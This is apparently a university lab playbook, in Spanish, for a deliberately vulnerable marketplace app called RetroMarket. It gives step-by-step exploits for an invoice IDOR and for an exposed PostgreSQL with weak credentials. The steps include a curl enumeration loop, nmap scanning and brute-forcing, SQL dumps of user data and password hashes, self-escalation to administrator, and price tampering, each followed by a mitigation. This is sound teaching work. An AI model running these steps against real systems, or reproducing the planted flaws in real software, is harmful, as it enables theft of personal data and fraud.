# Playbook de RetroMarket

Proyecto de Seguridad en Entornos de Desarrollo, UCA.

RetroMarket es un marketplace web de consolas, juegos y accesorios retro, desplegado en una máquina virtual Linux. Implementamos dos vulnerabilidades a propósito: una en el código (IDOR en las facturas) y otra en el servidor (puertos abiertos con credenciales débiles). El resto de la aplicación usa bcrypt para las contraseñas, consultas parametrizadas y validación de entradas, para que solo esas dos queden expuestas. Este documento reúne las herramientas que usamos, la infraestructura y los pasos para explotar cada vulnerabilidad.

| Vulnerabilidad | Nivel | Dónde está | Categoría OWASP | Severidad |
|---|---|---|---|---|
| IDOR en facturas | Código | `GET /facturas/:id` | A01:2021 Broken Access Control | Alta |
| Puertos abiertos y credenciales débiles | Servidor | `install.sh` y `docker-compose.yml` | A05:2021 Security Misconfiguration | Crítica |

## 1. Equipo

- Diego Alejandro Montoya Ramírez: backend (autenticación, roles, productos, facturas y base de datos) y revisión de pull requests.
- Anderson Miguel Hernández Gutiérrez: infraestructura (VM, Nginx, systemd, Docker e `install.sh`).
- José Alejandro Alvarenga Guerra: módulos de vendedor y administrador (rutas y vistas).
- Brandon Josué Cornejo Sánchez: módulo de comprador (catálogo, bolsa y facturas).
- César Eduardo Navarrete Chavarría: diseño CSS, QA, README y playbook.

## 2. Herramientas, software y plugins

### Desarrollo

| Categoría | Herramienta | Versión |
|---|---|---|
| Runtime | Node.js | 20 LTS |
| Framework backend | Express (CommonJS) | ^5.3.0 |
| Sesiones | express-session | ^1.19.0 |
| Hash de contraseñas | bcrypt | ^6.0.0 |
| Driver de base de datos | pg, sin ORM y con consultas parametrizadas | ^8.23.1 |
| Subida de imágenes | multer | ^2.5.0 |
| Recarga en desarrollo | nodemon | ^3.1.14 |
| Base de datos | PostgreSQL en Docker | 16 |
| Frontend | HTML, CSS y JavaScript sin frameworks | |
| Editor | VS Code con las extensiones ESLint y Prettier | |
| Control de versiones | Git y GitHub con GitFlow | |

La única dependencia externa del frontend es la tipografía de Google Fonts.

### Despliegue

| Categoría | Herramienta |
|---|---|
| Virtualización | VirtualBox |
| Sistema operativo | Ubuntu Server 24.04 LTS |
| Contenedores | Docker Engine y Docker Compose (solo para la base de datos) |
| Servidor web | Nginx como proxy inverso |
| Servicio | systemd (`retromarket.service`) |
| Firewall | UFW |
| Automatización | `install.sh`, instala todo en menos de 30 minutos |

### Herramientas para el ataque

- Nmap, para encontrar los puertos y servicios abiertos.
- `psql` (paquete `postgresql-client`), para conectarse directo a la base de datos.
- `curl`, para hacer peticiones a la API desde la terminal.
- Un navegador con DevTools, sobre todo las pestañas Sources y Network.

En Kali Linux ya vienen todas. En Ubuntu se instalan con `sudo apt install nmap curl postgresql-client`.

## 3. Infraestructura

La aplicación corre en una sola máquina virtual. Solo se llega a ella por cable Ethernet (RJ45) dentro de la red del laboratorio. En los pasos de este documento, `IP_VM` es la dirección IP de esa máquina.

```
Red del laboratorio (cable Ethernet RJ45)
        |
        v
+--------------- VM Ubuntu Server 24.04 LTS (IP_VM) ---------------+
|                                                                  |
|  Nginx :80 y :8080  --->  Node.js + Express en :3000             |
|                           servicio retromarket.service           |
|                           usuario retroapp (sin root)            |
|                           /opt/retromarket/backend               |
|                                    |                             |
|                                    v                             |
|              PostgreSQL 16 en Docker (retromarket-db)            |
|              publicado en :5432 y :5433                          |
|                                                                  |
|  UFW: permite 22, 80, 3000, 5432, 5433 y 8080                    |
+------------------------------------------------------------------+
```

| Puerto | Servicio | ¿Debería estar abierto? |
|---|---|---|
| 22 | SSH | Sí, para administrar la máquina |
| 80 | Nginx, entrada normal al sitio | Sí |
| 3000 | Node directo, sin pasar por Nginx | No |
| 5432 | PostgreSQL | No |
| 5433 | PostgreSQL, puerto alternativo | No |
| 8080 | Nginx, segunda entrada al mismo sitio | No |

El backend está organizado en capas: las rutas reciben la petición, los servicios tienen la lógica y solo los repositorios consultan la base de datos. La sesión y los permisos por rol se revisan en un middleware propio (`backend/src/middleware/auth.js`). Los roles son público (sin sesión), comprador, vendedor y administrador.

### Instalación

```
git clone https://github.com/Dmontoya2212/Proyecto_SED.git
cd Proyecto_SED
sudo bash install.sh
```

El script instala los paquetes base, Nginx y UFW; instala Node 20 y Docker si no existen; crea el usuario de sistema `retroapp` sin acceso a shell; copia el proyecto a `/opt/retromarket` e instala las dependencias con `npm ci`; levanta PostgreSQL en Docker y carga el esquema y los datos de prueba; registra el backend como servicio de systemd; y al final configura Nginx y el firewall. Cuando termina muestra cuánto tardó y si respondieron los puertos 80, 3000 y 8080.

Si en el laboratorio no hay internet, se puede dejar la imagen de PostgreSQL en un archivo `postgres16.tar` junto al script y el instalador la carga sin descargarla.

### Credenciales de prueba

| Rol | Usuario | Contraseña |
|---|---|---|
| Administrador | admin@retromarket.com | admin123 |
| Vendedor | mario@retromarket.com | mario123 |
| Comprador | luna@retromarket.com | luna123 |
| Comprador | sara@retromarket.com | sara123 |
| Base de datos | retro | 123456 |

## 4. Vulnerabilidad de código: IDOR en las facturas

### Qué es

IDOR (Insecure Direct Object Reference) pasa cuando el servidor entrega un recurso solo porque el usuario conoce su identificador, sin revisar si le pertenece. Está en la categoría A01:2021 Broken Access Control del OWASP Top 10 y corresponde al CWE-639 (Authorization Bypass Through User-Controlled Key).

### Dónde está

La ruta `GET /facturas/:id` de `backend/src/routes/facturasRoutes.js` exige sesión iniciada (`requiereLogin`) y llama a `obtener(id)` en `backend/src/services/facturasService.js`. Esa función busca la factura por su número y la devuelve sin comparar el `comprador_id` de la factura con el usuario de la sesión.

La consulta de `facturasRepo.buscarPorId` une la factura con la tabla de usuarios, así que la respuesta trae el nombre, el correo y la dirección del comprador, además de los productos, cantidades y el total. Los números de factura son consecutivos (columna `SERIAL`), así que no hay que adivinar: basta con ir sumando de uno en uno.

### Preparación

La base de datos arranca sin facturas. Si nadie ha comprado todavía, primero hay que generar una:

1. Entrar a `http://IP_VM` e iniciar sesión como `luna@retromarket.com` / `luna123`.
2. Agregar productos a la bolsa y generar la factura. El sitio redirige a `http://IP_VM/factura.html?id=1`.
3. Cerrar sesión.

### Pasos para explotarla desde el navegador

1. Iniciar sesión con otra cuenta, por ejemplo `sara@retromarket.com` / `sara123`, o con una cuenta nueva creada en `http://IP_VM/registro.html`.
2. Abrir `http://IP_VM/factura.html?id=1`.
3. La página muestra la factura de Luna con su nombre, correo, dirección y compras, aunque la sesión es de Sara.
4. Cambiar el `id` a 2, 3, 4... para ver las demás facturas. En `http://IP_VM/facturas/1` se ve el JSON completo que devuelve la API.

### Pasos para enumerar todas las facturas con curl

Primero se inicia sesión y se guarda la cookie:

```
curl -s -c cookie.txt -H "Content-Type: application/json" \
  -d '{"email":"sara@retromarket.com","password":"sara123"}' \
  http://IP_VM/auth/login
```

Luego se recorren los números de factura con esa cookie:

```
for i in $(seq 1 50); do
  curl -s -b cookie.txt http://IP_VM/facturas/$i
  echo
done
```

Las facturas que existen devuelven los datos del comprador. En nuestra prueba, con la sesión de Sara, la factura 1 respondió así:

```
{"id":1,"comprador_id":3,"total":"259.90","nombre":"Luna García",
 "email":"luna@retromarket.com","direccion":"Av. Pixel 42",
 "items":[{"producto_nombre":"Nintendo Game Boy","cantidad":1,...}]}
```

Las que no existen responden `{"error":"Factura no encontrada"}`. Funciona con cualquier rol, también con una cuenta de vendedor. Sin sesión, el servidor responde `{"error":"Debes iniciar sesión"}`.

### Impacto

Fuga de datos personales de todos los compradores: nombre, correo, dirección de envío e historial de compras. Con eso un atacante sabe dónde vive cada cliente y puede mandarle correos de phishing creíbles, porque conoce lo que compró.

### Evidencia que se debe capturar

La sesión de Sara mostrando la factura de Luna en el navegador y la salida del ciclo de curl con facturas de varios compradores.

### Mitigación

En `obtener`, recibir también el usuario de la sesión y comparar `factura.comprador_id` con `req.session.usuario.id`. Si no coinciden y el usuario no es administrador, responder 404. Usamos 404 y no 403 para que el servidor no confirme que la factura existe.

## 5. Vulnerabilidad de servidor: puertos abiertos y credenciales débiles

### Qué es

Una mala configuración del servidor deja expuestos a la red servicios que solo deberían ser accesibles dentro de la máquina. Está en la categoría A05:2021 Security Misconfiguration del OWASP Top 10 y corresponde al CWE-668 (Exposure of Resource to Wrong Sphere). Como la base de datos usa una contraseña débil, también aplica el CWE-1391 (Use of Weak Credentials).

### Dónde está

En `install.sh` el firewall niega todo lo entrante por defecto, pero después se abren cuatro puertos de más:

```
sudo ufw allow 3000/tcp
sudo ufw allow 5432/tcp
sudo ufw allow 5433/tcp
sudo ufw allow 8080/tcp
```

En `docker-compose.yml` PostgreSQL se publica en `0.0.0.0:5432` y `0.0.0.0:5433`, es decir, en todas las interfaces de red. Docker además escribe sus propias reglas de iptables al publicar un puerto, así que el contenedor quedaría alcanzable aunque UFW no lo permitiera.

La contraseña de la base de datos es `123456` y el nombre del usuario (`retro`) aparece en un comentario del código HTML de `registro.html`, visible para cualquiera que abra el código fuente de la página.

Qué expone cada puerto:

- 3000: el backend de Node sin pasar por Nginx, saltándose el proxy y cualquier control que se ponga ahí.
- 8080: una segunda entrada de Nginx al mismo sitio, que nadie necesita.
- 5432 y 5433: la base de datos completa, directo desde la red.

### Pasos para explotarla

#### Paso 1. Reconocimiento

```
nmap -sV -p- IP_VM
```

Usamos `-p-` para revisar los 65535 puertos, porque el escaneo por defecto de Nmap solo revisa los 1000 más comunes y puede saltarse el 5433. Deben aparecer abiertos el 22 (SSH), 80 y 8080 (Nginx), 3000 (Node) y 5432 y 5433 (PostgreSQL).

#### Paso 2. Comprobar el acceso a Node sin Nginx

```
curl -i http://IP_VM/productos
curl -i http://IP_VM:3000/productos
```

Los dos devuelven el catálogo en JSON. La respuesta del puerto 80 trae la cabecera `Server: nginx/...` y la del 3000 no: ahí se está hablando directo con Express, sin pasar por el proxy.

#### Paso 3. Obtener el usuario de la base de datos

Abrir `http://IP_VM/registro.html`, entrar a DevTools, pestaña Sources (o clic derecho y "Ver código fuente"), y buscar el comentario:

```
<!-- el usuario db es: retro -->
```

#### Paso 4. Adivinar la contraseña

Probar contraseñas comunes con ese usuario. `123456` es la primera de casi cualquier lista. También se puede automatizar con el script de Nmap:

```
nmap -p 5432 --script pgsql-brute --script-args userdb=usuarios.txt,passdb=claves.txt IP_VM
```

Donde `usuarios.txt` contiene `retro` y `claves.txt` es una lista de contraseñas comunes.

#### Paso 5. Conectarse a la base de datos

```
psql "postgresql://retro:123456@IP_VM:5432/retromarket"
```

Una vez dentro, `\dt` muestra las tablas: `usuarios`, `productos`, `facturas` y `factura_items`.

#### Paso 6. Extraer los datos

```
SELECT id, nombre, email, rol, direccion, password_hash FROM usuarios;
SELECT * FROM facturas;
SELECT * FROM factura_items;
```

Salen todos los correos, direcciones y hashes de contraseña (bcrypt), y todas las compras. Los hashes no se revierten directo, pero se pueden atacar sin conexión con un diccionario.

#### Paso 7. Darse permisos de administrador

Crear una cuenta normal en `http://IP_VM/registro.html`, por ejemplo `atacante@test.com`, y desde `psql`:

```
UPDATE usuarios SET rol = 'administrador' WHERE email = 'atacante@test.com';
```

Hay que cerrar sesión y volver a entrar, porque el rol se guarda en la sesión al iniciarla; antes de eso el servidor sigue respondiendo "No tienes permiso". Al entrar de nuevo aparecen en el menú las opciones Productos y Usuarios del panel de administración, desde donde se pueden editar o borrar usuarios y productos.

#### Paso 8. Alterar la tienda

Bajar todos los precios a un centavo y comprar con una cuenta de comprador:

```
UPDATE productos SET precio = 0.01;
```

La factura sale con el precio alterado, porque el backend toma el precio de la base de datos. En nuestra prueba, tres PlayStation Classic costaron $0.03 en vez de $537.00. Con el mismo acceso se podrían borrar todos los datos con `TRUNCATE`, pero para demostrar el impacto basta con lo anterior.

### Impacto

Control total de la base de datos sin pasar por la aplicación: lectura de usuarios, hashes y datos personales, escalada a administrador y modificación de precios y compras.

### Evidencia que se debe capturar

La salida de Nmap con los puertos abiertos, el comentario en el código fuente de `registro.html`, la sesión de `psql` conectada desde otra máquina, la consulta de la tabla `usuarios`, el panel de administración con la cuenta del atacante y la factura con los precios alterados.

### Mitigación

Dejar en UFW solo el 22 y el 80 (y 443 si se agrega HTTPS). Publicar PostgreSQL solo en `127.0.0.1` o no publicarlo. Hacer que Node escuche en `127.0.0.1` para que todo pase por Nginx, y quitar el `listen 8080`. Usar una contraseña fuerte para la base de datos, leída desde una variable de entorno, y no dejar datos de configuración en comentarios del frontend.

## 6. Flujo de trabajo en GitHub

Trabajamos con GitFlow. Las ramas permanentes son `main` (entrega) y `develop` (integración). Cada tarea sale de `develop` en su propia rama `feature/*` o `fix/*` y vuelve por pull request, que revisa Diego antes de fusionar.
